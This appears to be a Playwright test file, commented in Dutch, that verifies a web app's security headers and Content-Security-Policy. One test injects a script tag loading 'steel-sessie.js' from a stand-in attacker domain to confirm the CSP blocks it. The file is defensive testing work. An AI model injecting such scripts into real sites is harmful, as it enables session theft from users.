import { expect, test, type Page } from "@playwright/test";
import { admin, login } from "./helpers";

// Issue #172: de beveiligingsheaders uit next.config.ts (tweede verdediging tegen XSS en clickjacking).

/** Verzamelt elke keer dat de Content-Security-Policy iets blokkeert. Zo zie je of de CSP de app zelf breekt. */
async function collectCspViolations(page: Page) {
  const violations: string[] = [];
  await page.exposeFunction("reportCspViolation", (text: string) => violations.push(text));
  await page.addInitScript(() => {
    document.addEventListener("securitypolicyviolation", (event) => {
      (window as unknown as { reportCspViolation: (text: string) => void }).reportCspViolation(
        `${event.violatedDirective} ${event.blockedURI}`,
      );
    });
  });
  return violations;
}

test.describe("Beveiligingsheaders", () => {
  for (const path of ["/login", "/searches/new"]) {
    test(`${path} stuurt de CSP mee en zegt niet welk framework we gebruiken`, async ({ request }) => {
      const response = await request.get(path);
      const headers = response.headers();

      expect(headers["content-security-policy"]).toContain("script-src 'self'");
      expect(headers["content-security-policy"]).toContain("frame-ancestors 'none'");
      expect(headers["x-content-type-options"]).toBe("nosniff");
      expect(headers["strict-transport-security"]).toContain("max-age=");
      expect(headers["x-powered-by"]).toBeUndefined();
    });
  }

  test("de CSP blokkeert niets van de app zelf", async ({ page }) => {
    const violations = await collectCspViolations(page);

    await login(page);
    await page.getByRole("link", { name: "Nieuwe zoekopdracht" }).click();
    await expect(page.getByRole("checkbox").first()).toBeVisible();
    await page.getByRole("button", { name: "Uitloggen" }).click();
    await login(page, admin);
    await page.getByRole("link", { name: "Beheer" }).click();
    await expect(page.getByRole("heading", { level: 2, name: "Laatste fouten" })).toBeVisible();

    expect(violations).toEqual([]);
  });

  test("de CSP blokkeert een script van een ander domein (bijv. na XSS)", async ({ page }) => {
    await page.goto("/login");

    const blocked = await page.evaluate(
      () =>
        new Promise<string>((resolve) => {
          document.addEventListener("securitypolicyviolation", (event) => resolve(event.violatedDirective));
          const script = document.createElement("script");
          script.src = "https://aanvaller.example/steel-sessie.js";
          document.head.append(script);
        }),
    );

    expect(blocked).toMatch(/^script-src/);
  });
});
